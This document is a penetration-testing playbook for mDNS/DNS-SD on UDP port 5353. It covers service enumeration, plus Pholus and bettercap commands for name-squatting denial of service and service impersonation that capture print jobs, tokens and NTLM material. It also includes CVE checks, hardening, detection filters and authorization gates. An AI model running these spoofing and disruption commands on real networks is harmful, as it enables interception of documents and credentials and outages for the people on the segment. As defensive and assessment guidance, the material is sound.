# 5353/UDP mDNS and DNS-SD Field Playbook

## mDNS/DNS-SD protocol basics

- **When to use:** Any link-local assessment where hosts resolve names without a unicast DNS server, or where service discovery must be mapped before further testing.
- **Preconditions:** Attacker host on the same L2 segment (mDNS is not routed), multicast permitted, `nmap`/`avahi-utils`/`tshark` installed. Some NICs and Wi-Fi APs filter 224.0.0.251; verify traffic is actually seen.
- Protocol facts that drive testing decisions:
  1. Transport: UDP/5353; multicast groups 224.0.0.251 (IPv4), FF02::FB (IPv6).
  2. `.local.` names resolve via mDNS only.
  3. QU (query-unicast) bit in the question requests a unicast reply instead of multicast.
  4. Responders must drop IPv4 packets whose source is off the local subnet, and IPv6 packets from non-link-local sources unless configured as a proxy. Gateways and reflectors deliberately widen this boundary — a reflector present means mDNS traffic crosses segments.
  5. Probing/announcement phases enforce name uniqueness → forged conflicts cause renames or DoS.

## DNS-SD service model

- **When to use:** Mapping the attack surface of printers, media, device bridges, and dev interfaces exposed on the segment.
- Service names follow `_<service>._tcp.local.` / `_<service>._udp.local.`. Common types: `_ipp._tcp` (printing), `_airplay._tcp`, `_http._tcp`, `_adb._tcp`.
- Enumeration sequence: query `_services._dns-sd._udp.local.` for service types → resolve instance PTR targets → fetch SRV (host/port), TXT (metadata), A/AAAA (addresses).
- `_adb._tcp` and the Android 11+ `_adb-tls-*` variants only indicate an ADB service exists. Discovery grants no access to an authenticated device — proceed to separate ADB service testing.

## Enumerate mDNS services (nmap)

- **When to use:** Quick host-level service inventory; prefer when no multicast-capable tooling is available.
- **Preconditions:** nmap with NSE; root not strictly required for the targeted scan, required for broadcast.

```
nmap -sU -p 5353 --script=dns-service-discovery
```

- Segment-wide sweep (listen on the segment, enumerate all DNS-SD types and instances):

```
sudo nmap --script=broadcast-dns-service-discovery
```

## Enumerate with avahi-browse (Linux)

- **When to use:** Interactive, continuous discovery on a Linux attacker box that is on the target segment.
- **Preconditions:** `avahi-utils` installed; host must have a resolvable/valid link address; daemon conflict possible with mDNSResponder.

```
# List service types
avahi-browse -bt _services._dns-sd._udp
# Browse all services and resolve to host/port
avahi-browse -art
```

## Enumerate with dns-sd (macOS)

- **When to use:** Attacker workstation is macOS; no extra packages needed.

```
# Browse all HTTP services
dns-sd -B _http._tcp
# Enumerate service types
dns-sd -B _services._dns-sd._udp
# Resolve a specific instance to SRV/TXT
dns-sd -L "My Printer" _ipp._tcp local
```

## Capture and filter mDNS traffic (tshark)

- **When to use:** Need to see what devices announce, detect spoofing, or extract advertised TXT records.

```
# Live capture
sudo tshark -i -f "udp port 5353" -Y mdns
# Only DNS-SD service list queries
sudo tshark -i -f "udp port 5353" -Y "dns.qry.name == \"_services._dns-sd._udp.local\""
```

- Filter for the response side (SRV/TXT of interest) instead of the service-list query when hunting a specific service.

```
sudo tshark -i -f "udp port 5353" -Y "mdns.resp.name contains \"_adb\""
```

## Pholus toolkit

- **When to use:** Legacy environment where nmap/avahi cannot perform reverse sweeps or active probes.
- **Preconditions:** Checked-out revision of the Pholus Python 3 port; upstream repo is unmaintained — validate flags against the actual revision and run only in an isolated, authorized environment; Python 3 with compatible dependencies.

```
# Passive sniff (timeout seconds)
sudo python3 pholus3.py -stimeout 60
# Enumerate service types
sudo python3 pholus3.py -sscan
# Send generic mDNS requests
sudo python3 pholus3.py --request
# Reverse mDNS sweep of a subnet
sudo python3 pholus3.py -rdns_scanning 192.168.2.0/24
```

## mDNS name-probing interference (DoS / name squatting)

- **When to use:** Validating whether a critical device can be denied its name, or whether duplicate-name conflicts are handled gracefully.
- **Preconditions:** Explicit written authorization plus a maintenance window or isolated lab. This is disruptive active testing on the production segment — never run it on a shared or user-facing network without a scheduled window.
- Impact: probing-phase hosts that receive forged conflicts rename themselves or abort registration, delaying or preventing service discovery.

```
# Block new devices from taking names by auto-faking responses
sudo python3 pholus3.py -afre -stimeout 1000
```

1. Capture baseline announcements before starting (`sudo tshark -i -f "udp port 5353" -Y mdns`).
2. Start the faking responder.
3. Observe the target renaming, failing to appear in service lists, or dropping off the segment's discovery view.
4. Restore normal state by stopping the responder and confirming the target re-registers.

## Service spoofing / impersonation (MitM)

- **When to use:** Determining whether clients authenticate the responder or send sensitive content to a service before validating it.
- **Preconditions:** Authorized lab segment; the target client must be on the same link; legal sign-off for credential interception/relay testing; a way to return traffic to the real service if you want to observe, not just capture.
- What it proves:
  1. Spoofing `_ipp._tcp` / `_printer._tcp` captures print jobs (documents, badges, invoices).
  2. Spoofing HTTP/HTTPS services lures clients to harvest tokens/cookies or serve payloads.
  3. A client that negotiates NTLM to the spoofed service exposes Windows authentication material — relaying it additionally requires the separate relay prerequisites (network position plus relay tool), so capture and relay must be assessed as two distinct tests.

### bettercap zerogod

- **Preconditions:** bettercap with the `zerogod` module available; root; host on the target segment; a designated interface (`-iface`).

```
# Start mDNS/DNS-SD discovery
sudo bettercap -iface -eval "zerogod.discovery on"
```

```
# Show all services seen from a host
> zerogod.show 192.168.1.42
# Show full DNS records for a host (newer bettercap)
> zerogod.show-full 192.168.1.42
# Impersonate all services of a target host automatically
> zerogod.impersonate 192.168.1.42
```

```
# Save IPP print jobs to disk while impersonating a printer
> set zerogod.ipp.save_path ~/.bettercap/zerogod/documents/
> zerogod.impersonate 192.168.1.42
```

```
# Replay previously captured services
> zerogod.save 192.168.1.42 target.yml
> zerogod.advertise target.yml
```

- Procedure for a controlled impersonation test:
  1. `zerogod.discovery on`, then `zerogod.show <target>` to confirm what the target advertises.
  2. `zerogod.save <target> target.yml` to keep an exact copy of the record set for replay.
  3. `zerogod.impersonate <target>` and simultaneously run a client-side discovery (avahi-browse / dns-sd -B) to confirm the fake wins resolution.
  4. Attempt the client workflow (print job, HTTP request, device pairing) and record what the client transmits before any validation.
  5. `zerogod.advertise target.yml` to replay a previously captured service set for regression or detection testing.

## WebRTC and mDNS candidate names

- **When to use:** A `.local` name appears in ICE candidates from authorized signaling or a capture and needs origin confirmation.
- Modern browsers replace host IPs in ICE candidates with random mDNS names; the browser itself resolves them internally during ICE. Names are random per session, are not stable device hostnames, and are not resolvable outside the browser's lifetime/privacy scope.
- Test only from the same link as the endpoint, and treat the name as a session artifact rather than a hostname.
- Distinguish two cases: a candidate carrying a random `.local` name = mDNS obfuscation; a candidate carrying a plain IP = obfuscation disabled and the IP exposed via ICE signaling (that IP was never "captured via mDNS").

## Browser policy: expose real local IPs instead of mDNS names

- **When to use:** Debugging or intentionally permitting a managed browser to reveal local IPs to selected origins (e.g., an internal tool needing ICE host candidates).
- **Preconditions:** Managed Chrome/Edge (enterprise policy), admin rights. The `chrome://flags/#enable-webrtc-hide-local-ips-with-mdns` experiment is version-dependent and is not durable enterprise configuration — use policy, not the flag.
- Chrome Windows policy path: `HKLM\Software\Policies\Google\Chrome\WebRtcLocalIpsAllowedUrls`, with allowlisted origins as numbered string values. Edge uses its own vendor policy path (`HKLM\Software\Policies\Microsoft\Edge\WebRtcLocalIpsAllowedUrls`).
- Deploy via the browser's policy UI or enterprise management tooling rather than manual registry edits, then verify the effective policy (chrome://policy on Chrome, edge://policy on Edge) and confirm ICE candidates now carry plain IPs.

## Implementation vulnerabilities to check first (version-dependent)

- **When to use:** Client-side or gateway-side review — check the installed product version before attempting anything; most entries are local-crash or DoS conditions, not remote code execution.
- **Preconditions:** Identify the exact product and build on the segment (Avahi package version, WLC train, Apple platform version). None of these are general-purpose network exploits; most need local access or sustained crafted traffic.

| Product | Identifier | Precondition / vector | Impact | Remediation |
|---|---|---|---|---|
| Avahi (Debian/Ubuntu) | CVE-2023-38469 … CVE-2023-38473 | Reachable-assertion bugs in avahi-daemon; vectors differ per ID | avahi-daemon terminates → discovery outage until restart | Install distribution's fixed Avahi package (USN-6487-1) |
| Avahi (D-Bus path) | CVE-2023-1981 | D-Bus-related path | Daemon termination | Same package update |
| Cisco IOS XE WLC mDNS gateway | CVE-2024-20303 | Unauthenticated adjacent WLAN attacker; sustained stream of crafted mDNS | Controller CPU high, possible AP tunnel disconnects | Patch/upgrade the WLC; rate-limit mDNS |
| Apple mDNSResponder | CVE-2024-44183 | Local app on iOS/iPadOS 18 (and matching advisory for other Apple releases) | Denial of service | Update to patched Apple release |
| Apple mDNSResponder | CVE-2025-31222 | Local user on macOS Sequoia 15.5 | Local privilege escalation (not remote mDNS); no established iPhone impact | Update to macOS 15.5+ |

- Check Avahi package state on the target host:

```
dpkg -l avahi-daemon avahi-utils
```

## Defensive hardening

- **When to use:** Producing the remediation section of the report.
- Segmentation:
  1. Do not route 224.0.0.251 / FF02::FB between security zones.
  2. If discovery must be bridged, use an mDNS gateway with origin allowlists and rate limits, and never a full reflector.

| Platform | Control | Where | Notes |
|---|---|---|---|
| Windows (legacy, per host) | `EnableMDNS = 0` (DWORD) + reboot | `HKLM\SYSTEM\CurrentControlSet\Services\Dnscache\Parameters\EnableMDNS` | Affects the Windows DNS Client only, not Bonjour/app-level responders; verify traffic on the exact build |
| Windows (policy-backed) | Configure multicast DNS (mDNS) protocol → Disabled | `HKLM\Software\Policies\Microsoft\Windows NT\DNSClient\EnableMDNS` | Available where ADMX templates expose it. Distinct from the older `EnableMulticast` value used for LLMNR |
| Windows Firewall | Disable built-in "mDNS (UDP-In)" rule (at least Domain profile) | Windows Defender Firewall with Advanced Security | Blocks inbound mDNS processing; home/roaming functionality may break |
| Linux (Avahi) | `disable-publishing=yes`; `allow-interfaces=` / `deny-interfaces=` | `/etc/avahi/avahi-daemon.conf` | Restrict publishing and interfaces |
| Linux (Avahi) | `check-response-ttl=yes` | `/etc/avahi/avahi-daemon.conf` | Rejects responses with TTL ≠ 255 |
| Linux (Avahi) | Avoid `enable-reflector=yes`; use `reflect-filters=` allowlists | `/etc/avahi/avahi-daemon.conf` | Avahi man page warns that reflection combined with wide-area DNS is a security risk |
| macOS | Block inbound mDNS at host/network firewall where Bonjour is unnecessary | host/network firewall rules | Per-subnet scoping |
| Segmentation | Disable multicast forwarding between zones | switch/router config | Primary control against cross-zone spoofing |

## Detection and monitoring

- **When to use:** Validating that hardening blocks spoofing and building detections.
- Alert on:
  1. Surge in `_services._dns-sd._udp.local.` queries (enumeration).
  2. Sudden change of SRV/TXT for a critical service (instance name, port, TXT metadata, or address change without a corresponding host change).
  3. Same instance name advertised from two different source IPs on one link (name squatting / impersonation).
- Local tshark checks for the same signals:

```
# Detect the same instance advertised from multiple sources
sudo tshark -i -f "udp port 5353" -Y "mdns.resp.name" -T fields -e mdns.resp.name -e ip.src
```

```
# Detect announcements from sources outside the expected subnet
sudo tshark -i -f "udp port 5353" -Y "mdns.resp.name" -T fields -e ip.src | sort -u
```

- Browser-side check that a segment is not leaking local IPs: capture ICE signaling from a test call and confirm candidates carry random `.local` names, not plain addresses.

## Tooling quick reference

| Tool | Purpose | Key invocation |
|---|---|---|
| nmap NSE `dns-service-discovery` | Host-level mDNS/DNS-SD scan | `nmap -sU -p 5353 --script=dns-service-discovery` |
| nmap NSE `broadcast-dns-service-discovery` | Segment-wide discovery | `sudo nmap --script=broadcast-dns-service-discovery` |
| avahi-browse | Interactive browse/resolve (Linux) | `avahi-browse -art` |
| dns-sd | Interactive browse/resolve (macOS) | `dns-sd -B _services._dns-sd._udp` |
| tshark | Capture and filter | `sudo tshark -i -f "udp port 5353" -Y mdns` |
| Pholus (legacy) | Reverse sweep, probing, DoS, spoof helpers | `sudo python3 pholus3.py -rdns_scanning 192.168.2.0/24` |
| bettercap `zerogod` | Discover, save, advertise, impersonate | `zerogod.impersonate <ip>` |

## Authorization gates before running this playbook

1. Written scope covering the target segment, the mDNS UDP/5353 traffic, and any active spoofing.
2. Explicit approval for disruptive actions: name-probing interference (DoS) and service impersonation — both are in the MITM class.
3. Confirm whether an mDNS gateway or reflector exists; it changes the blast radius of forged traffic beyond the local segment.
4. Confirm no production device relies on the service being impersonated for safety, printing, or device provisioning.
5. For credential relay testing, obtain separate authorization covering interception and relay.
